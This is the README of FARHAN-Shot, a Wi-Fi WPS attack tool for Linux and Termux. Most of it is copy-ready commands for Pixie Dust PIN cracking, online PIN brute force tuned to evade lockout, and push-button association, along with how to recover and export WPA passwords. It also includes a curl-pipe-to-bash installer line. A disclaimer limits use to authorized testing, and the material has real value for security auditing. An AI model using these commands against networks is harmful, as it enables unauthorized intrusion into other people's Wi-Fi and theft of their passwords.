<div align="center">

<img src="https://user-images.githubusercontent.com/75953873/115979290-66309900-a55b-11eb-8259-4b125efc42bb.png" width="480"/>

# FARHAN-Shot

### Advanced WPS Penetration Testing Tool -- v2.1.0

[![Python](https://img.shields.io/badge/Python-3.6+-yellow?style=flat-square&logo=python)](https://python.org)
[![Platform](https://img.shields.io/badge/Platform-Linux%20%7C%20Kali%20%7C%20Termux-orange?style=flat-square)](https://termux.com)
[![License](https://img.shields.io/badge/License-MIT-blue?style=flat-square)](LICENSE)
[![Root](https://img.shields.io/badge/Root-Required-red?style=flat-square)]()
[![Author](https://img.shields.io/badge/Author-Gtajisan-green?style=flat-square)](https://github.com/Gtajisan)

> [!] **For educational and authorized penetration testing only.**
> Do NOT use on networks you do not own or have explicit written permission to test.
> The author accepts no responsibility for misuse.

</div>

---

## Table of Contents

- [Overview](#overview)
- [Features](#features)
- [Requirements](#requirements)
- [Installation](#installation)
- [Quick Start](#quick-start)
- [Full Command Reference](#full-command-reference)
- [Usage Examples](#usage-examples)
  - [Pixie Dust Attack](#1-pixie-dust-attack--k)
  - [Online Bruteforce](#2-online-bruteforce--b)
  - [Scan Only](#3-scan-only)
  - [Specific PIN](#4-specific-pin)
  - [All Pins Mode](#5-all-pins-mode)
  - [JSON Output](#6-json-export)
  - [Loop Mode](#7-loop-mode)
  - [Push-Button Connect](#8-push-button-connect-pbc)
  - [Android / Termux](#9-android--termux)
- [Attack Flow Explained](#attack-flow-explained)
- [Troubleshooting](#troubleshooting)
- [Acknowledgements](#acknowledgements)

---

## Overview

**FARHAN-Shot** is a production-grade WPS security auditing tool that runs entirely in managed mode -- **no monitor mode required**.

It automates three attack vectors:

| Attack | Description |
|--------|-------------|
| **Pixie Dust** | Offline PIN cracking by exploiting weak nonce RNGs in vulnerable chipsets |
| **Online Bruteforce** | Systematic WPS PIN enumeration (Reaver-style, session-resumable) |
| **Push-Button (PBC)** | WPS push-button association |

Built on top of `wpa_supplicant`, it works on Kali Linux, any Debian-based distro, and Android via Termux with root.

---

## Features

- **108+ WPS PIN algorithms** -- covers virtually all consumer router brands
- **Pixie Dust** with 3-pass chipset-aware cracking (Ralink, Broadcom, Realtek)
- **Session-resumable bruteforce** -- saves progress, resume any time
- **Wi-Fi scanner** with colour-coded vulnerability rating and signal bars
- **Static PIN database** -- 3,336 entries from `pins.csv`
- **Auto-detects wireless interface** -- `-i` flag is optional
- **JSON credential export** for scripting and post-processing
- **`--scan-only`** / **`--channel`** scan filters
- **`--all-pins`** -- try every known algorithm for a BSSID
- **`--no-color`** for clean log files
- **NetworkManager conflict detection** with fix command
- **Android / Termux** fully supported

---

## Requirements

| Dependency | Purpose | Install |
|------------|---------|---------|
| Python 3.6+ | Runtime | `apt install python3` |
| `wpa_supplicant` | WPS exchanges | `apt install wpasupplicant` |
| `pixiewps` | Pixie Dust cracking | `apt install pixiewps` |
| `iw` | Wi-Fi scanning | `apt install iw` |
| Root access | Raw socket control | `sudo` / Termux root |

---

## Installation

### One-liner (Linux / Kali)

```bash
sudo apt update && sudo apt install -y wpasupplicant pixiewps iw python3
git clone --depth 1 https://github.com/Gtajisan/FARHAN-Shot.git
cd FARHAN-Shot
sudo python3 main.py --help
```

### One-liner (Termux / Android)

```bash
curl -sSf https://raw.githubusercontent.com/Gtajisan/FARHAN-Shot_Termux_installer/master/installer.sh | bash
```

### Manual Termux Setup

```bash
pkg update && pkg upgrade -y
pkg install root-repo -y
pkg install git tsu python wpa-supplicant pixiewps iw openssl -y
termux-setup-storage
git clone --depth 1 https://github.com/Gtajisan/FARHAN-Shot.git
cd FARHAN-Shot
sudo python3 main.py -i wlan0 -K
```

### Update

```bash
cd FARHAN-Shot && git pull
# or
python3 update.py
```

### Uninstall

```bash
sudo rm -rf FARHAN-Shot
```

---

## Quick Start

```bash
# Auto-detect interface, scan, pick target, Pixie Dust
sudo python3 FARHAN-Shot/main.py -i wlan0 --iface-down -K

# Specify interface explicitly
cd FARHAN-Shot && sudo python3 main.py -i wlan0 -K

# Attack a known BSSID directly
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K
```

> **Android pre-flight checklist:**
> 1. Turn Wi-Fi **off** in system settings
> 2. Turn on **Hotspot**
> 3. Turn on **Location**
> 4. Run with root (`sudo` or `tsu`)

---

## Full Command Reference

```
sudo python3 main.py [OPTIONS]
```

### Interface

| Flag | Description |
|------|-------------|
| `-i`, `--interface <wlan0>` | Wireless interface to use. Auto-detected if omitted. |

### Attack Modes

| Flag | Description |
|------|-------------|
| `-K`, `--pixie-dust` | Run Pixie Dust attack (offline crack, recommended first) |
| `-B`, `--bruteforce` | Online WPS PIN bruteforce |
| `--pbc` | WPS Push-Button Connect |

### Target

| Flag | Description |
|------|-------------|
| `-b`, `--bssid <MAC>` | Target AP BSSID -- skips interactive scan |
| `--ssid <name>` | Target SSID label (informational, shown in output) |

### PIN Options

| Flag | Description |
|------|-------------|
| `-p`, `--pin <PIN>` | Use a specific 4- or 8-digit PIN |
| `--all-pins` | Try every PIN generated by all algorithms, not just suggested |

### Scan Options

| Flag | Description |
|------|-------------|
| `--scan-only` | Print scan results and exit immediately |
| `--channel <n>` | Filter scan to a specific Wi-Fi channel |
| `-r`, `--reverse-scan` | Reverse the order of the network list |

### Pixie Dust Options

| Flag | Description |
|------|-------------|
| `-F`, `--pixie-force` | Run `pixiewps` with `--force` (tries full PIN range) |
| `-X`, `--show-pixie-cmd` | Print the exact `pixiewps` command to stdout |

### Output

| Flag | Description |
|------|-------------|
| `-w`, `--write` | Save credentials to `reports/stored.txt` and `reports/stored.csv` |
| `-o`, `--output <file.json>` | Append cracked credentials to a JSON file |
| `--no-color` | Strip ANSI color codes (useful when piping to a log file) |

### Advanced

| Flag | Description |
|------|-------------|
| `-d`, `--delay <n>` | Pause `n` seconds between PIN attempts |
| `--timeout <seconds>` | Per-connection WPS handshake timeout (default: `30`) |
| `-l`, `--loop` | After each attempt, return to the scan screen |
| `-v`, `--verbose` | Show raw `wpa_supplicant` debug output |
| `--iface-down` | Bring the interface down when the tool exits |
| `--mtk-wifi` | Activate MediaTek Wi-Fi driver (required on some Android SoCs) |
| `--vuln-list <file>` | Custom vulnerable device list (default: `vulnwsc.txt`) |

---

## Usage Examples

### 1. Pixie Dust Attack (`-K`)

The fastest and most effective attack. Captures WPS crypto material and cracks the PIN offline using `pixiewps`. No brute-forcing required if the AP is vulnerable.

```bash
# Auto-detect interface, scan, choose target interactively
sudo python3 main.py -K

# Specify interface
sudo python3 main.py -i wlan0 -K

# Skip scan -- attack a known BSSID directly
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K

# Attack with SSID label in output (purely informational)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF --ssid "MyRouter" -K

# Force full PIN range if normal run finds no PIN
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -F

# Show the exact pixiewps command being run (for manual debugging)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -X

# Save credentials to reports/ when cracked
sudo python3 main.py -i wlan0 -K -w

# Export cracked result to JSON
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -o results.json

# Increase timeout for slow/distant APs (default 30s)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K --timeout 60
```

**How it works:**

```
Your Device                  Target AP
    |                            |
    |------- WPS M1 ----------->|
    |<------ WPS M2 ------------|   <- Enrollee nonce (E-Nonce) captured
    |------- WPS M3 ----------->|
    |<------ WPS M4 ------------|   <- E-Hash1, E-Hash2 captured
    |------- WSC NACK ----------|   <- Intentional abort
    |                            |
    v
 pixiewps cracks PIN offline using captured data
```

---

### 2. Online Bruteforce (`-B`)

Systematically tries all 11,000 possible WPS PIN combinations. Slower but works on APs that are not Pixie Dust vulnerable.

```bash
# Start bruteforce from PIN 0000
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B

# Start from a specific PIN (resume point)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B -p 1234

# Add a 1-second delay between attempts (avoids WPS lockout)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B -d 1

# Add delay and save progress on Ctrl+C
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B -d 2 -w
```

> **Session resume:** If you press `Ctrl+C` during bruteforce, the current PIN position is saved to `~/.FARHAN-Shot/sessions/<BSSID>.run`. Next time you run with the same BSSID, you'll be asked if you want to resume.

**Progress display:**
```
[i] [############........] 61.5% | #6750 | PIN 6750001 | elapsed 00:12:34 | ETA 00:07:51 | 1.1s/pin
```

---

### 3. Scan Only

Display all nearby WPS-enabled networks with signal strength, security type, vendor, and vulnerability color-coding -- then exit without attacking.

```bash
# Scan and display all WPS networks
sudo python3 main.py --scan-only

# Scan only channel 6
sudo python3 main.py --scan-only --channel 6

# Scan only 5 GHz (channel 36)
sudo python3 main.py --scan-only --channel 36

# Scan with no color (pipe-friendly)
sudo python3 main.py --scan-only --no-color

# Scan with interface specified
sudo python3 main.py -i wlan0 --scan-only
```

**Scan table color guide:**

| Color | Meaning |
|-------|---------|
| [GREEN] Green | Likely vulnerable -- specific algorithm known, WPS2 absent |
| [BLUE] Cyan | Algorithm known, but WPS2 present (harder) |
| [RED] Red | WPS locked or WPA3 (likely not worth trying) |
| [YELLOW] Yellow | Already cracked (in `reports/stored.csv`) |
| White | Unknown OUI or generic algorithm only |

**Signal bar legend:**
```
[#####]  Excellent  (> -50 dBm)
[####.]  Good       (-50 to -60 dBm)
[###..]  Fair       (-60 to -70 dBm)
[##...]  Weak       (-70 to -80 dBm)
[#....]  Poor       (< -80 dBm)
```

---

### 4. Specific PIN

Use a known or suspected PIN without going through the full PIN generator.

```bash
# Try a specific 8-digit PIN
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -p 12345670

# Try a 4-digit first-half only (tool will zero-pad)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -p 1234

# Try specific PIN with Pixie Dust (collects data AND tests PIN)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -p 12345670
```

---

### 5. All-Pins Mode

Try every PIN produced by all 108+ registered algorithms in order. Useful when the OUI is unrecognised and you want to exhaust all possibilities.

```bash
# Try all generated PINs for a BSSID
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF --all-pins

# All pins with a 0.5s delay between each attempt
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF --all-pins -d 0.5

# All pins + save results
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF --all-pins -w -o found.json
```

---

### 6. JSON Export

Append every cracked credential to a structured JSON file for scripting, reporting, or integration with other tools.

```bash
sudo python3 main.py -i wlan0 -K -o /home/user/results.json
```

Output format (`results.json`):
```json
[
  {
    "bssid": "AA:BB:CC:DD:EE:FF",
    "essid": "HomeNetwork",
    "wps_pin": "12345670",
    "wpa_psk": "MySecretPass123",
    "timestamp": "2025-05-11 14:32:01"
  }
]
```

Multiple runs append to the same file -- the JSON array grows with each cracked network.

---

### 7. Loop Mode

Return to the scan screen automatically after each attack attempt. Ideal for auditing multiple APs in sequence without restarting the tool.

```bash
# Loop: scan -> pick -> attack -> scan again
sudo python3 main.py -i wlan0 -K -l

# Loop with result saving
sudo python3 main.py -i wlan0 -K -l -w -o audit.json

# Loop + reverse scan order (shows weakest signal first)
sudo python3 main.py -i wlan0 -K -l -r
```

Press `Ctrl+C` while in loop mode and confirm with `y` to exit cleanly.

---

### 8. Push-Button Connect (PBC)

If the target AP's WPS push-button is active (or has been recently pressed), associate directly without a PIN.

```bash
# PBC -- connect to any AP currently in PBC mode
sudo python3 main.py -i wlan0 --pbc

# PBC to a specific AP
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF --pbc
```

---

### 9. Android / Termux

```bash
# Standard Pixie Dust (most common usage on Android)
sudo python3 main.py -K

# If wlan0 disappears when Wi-Fi is disabled (MediaTek SoC)
sudo python3 main.py -i wlan0 -K --mtk-wifi

# Bring interface down when done (saves battery)
sudo python3 main.py -i wlan0 -K --iface-down

# Verbose output to diagnose wpa_supplicant issues
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -v
```

---

### Combined Real-World Examples

```bash
# Full audit: Pixie Dust, save TXT/CSV, export JSON, 60s timeout
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -w -o audit.json --timeout 60

# Quiet log-friendly scan (no color, redirect to file)
sudo python3 main.py -i wlan0 --scan-only --no-color > scan_$(date +%F).txt

# Targeted bruteforce with delay, resume on interrupt
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B -d 2 -w

# Loop across all APs, Pixie Dust, JSON export
sudo python3 main.py -i wlan0 -K -l -w -o session.json

# Channel 1 only, Pixie Dust, force mode, verbose
sudo python3 main.py -i wlan0 --channel 1 -K -F -v
```

---

## Attack Flow Explained

```
+---------------------------------------------+
|              FARHAN-Shot v2.1.0             |
+-----------------+---------------------------+
                  |
         +--------v--------+
         |   iw dev scan   |  Discovers all WPS-enabled APs
         |  (WiFiScanner)  |  Colour-codes by vulnerability
         +--------+--------+
                  |  User selects target
         +--------v--------+
         | wpa_supplicant  |  Starts WPS exchange
         |  WPS_REG cmd    |  Sends M1 -> collects M2,M3,M4...
         +--------+--------+
                  |
         +--------v--------+       +--------------------+
         |  Pixie Dust?    |--Yes-->   pixiewps offline  |
         |   -K flag       |       |   crack PIN from    |
         +--------+--------+       |   E-Hash1/E-Hash2  |
                  | No             +--------+-----------+
         +--------v--------+               |
         |   Bruteforce    |               | PIN found
         |  0000 -> 9999    |               |
         +--------+--------+      +--------v-----------+
                  |               |  Re-connect with   |
                  +--------------->  cracked PIN ->     |
                                  |  grab WPA-PSK      |
                                  +--------+-----------+
                                           |
                                  +--------v-----------+
                                  |  Print + Save       |
                                  |  BSSID / SSID /    |
                                  |  PIN / PSK / Time  |
                                  +--------------------+
```

---

## Troubleshooting

#### `RTNETLINK answers: Operation not possible due to RF-kill`
The interface is blocked by rfkill:
```bash
sudo rfkill unblock wifi
```

#### `Device or resource busy (-16)`
Another process (usually NetworkManager) is holding the interface:
```bash
sudo systemctl stop NetworkManager
# Then re-run the tool. Restore NetworkManager afterwards:
sudo systemctl start NetworkManager
```
Or use `--iface-down` to let the tool manage the interface itself.

#### `wpa_supplicant failed to create control socket`
A stale wpa_supplicant process is running:
```bash
sudo pkill wpa_supplicant
# Wait 2 seconds, then re-run
```

#### `pixiewps not found`
```bash
# Debian / Kali
sudo apt install pixiewps

# Termux
pkg install pixiewps
```

#### Interface disappears on Android (MediaTek SoC)
```bash
sudo python3 main.py -i wlan0 -K --mtk-wifi
```

#### Pixie Dust collects data but finds no PIN
The AP may not be vulnerable, or the RNG is strong. Try:
```bash
# Force full range search
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K -F

# Collect a fresh handshake (nonces expire)
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K --timeout 60
```

#### WPS lockout (`WPS-AP-SETUP-LOCKED`)
The AP locked WPS after repeated attempts. The tool backs off automatically with exponential delay (60s -> 120s -> ... -> 600s max). You can also:
```bash
# Switch to Pixie Dust which only needs one handshake
sudo python3 main.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K
```

#### No networks found in scan
```bash
# Toggle Wi-Fi off and on, then retry
sudo python3 main.py -i wlan0 --scan-only

# Android: disable system Wi-Fi, enable hotspot, enable location
```

---

## Screenshots

<p align="center">
<img width="48%" src="https://i.postimg.cc/fbzJnQL6/Screenshot-20231026-084714-Termux.png"/>
<img width="48%" src="https://i.postimg.cc/MKhWpDTR/Screenshot-20231029-202035-Termux.png"/>
</p>

---

## Acknowledgements

| Contributor | Contribution |
|-------------|-------------|
| [DRYGDRYG](https://github.com/drygdryg) | Core OneShot architecture |
| [rofl0r](https://github.com/rofl0r) | Initial OneShot implementation |
| [Wiire](https://github.com/wiire-a) | pixiewps development |
| [fr0stb1rd](https://github.com/fr0stb1rd) | 3WiFi WPS PIN algorithms |
| Monohrom | Testing, bug reports, ideas |
| Mohammad Al Amin | Source contributions |
| **FARHAN-MUH-TASIM / Gtajisan** | FARHAN-Shot creation & all enhancements |

---

<div align="center">

**Follow & Support**

<a href="https://youtu.be/5janYQg1-Yw?si=jua2TI2c_k9slAkC">
  <img src="https://raw.githubusercontent.com/rahuldkjain/github-profile-readme-generator/master/src/images/icons/Social/youtube.svg" height="30" width="40"/>
</a>
<a href="https://m.facebook.com/story.php?story_fbid=pfbid0EHHt7trGAv99XWDk1onVJ8XPTRZzv7KNfschNu7K9yjvo3Vh3jTLcxMPDkGm9D15l&id=100094924471568&mibextid=ZbWKwL">
  <img src="https://raw.githubusercontent.com/rahuldkjain/github-profile-readme-generator/master/src/images/icons/Social/facebook.svg" height="30" width="40"/>
</a>

<br><br>

*FARHAN-Shot -- built for security professionals and researchers.*
*Use responsibly.*

</div>
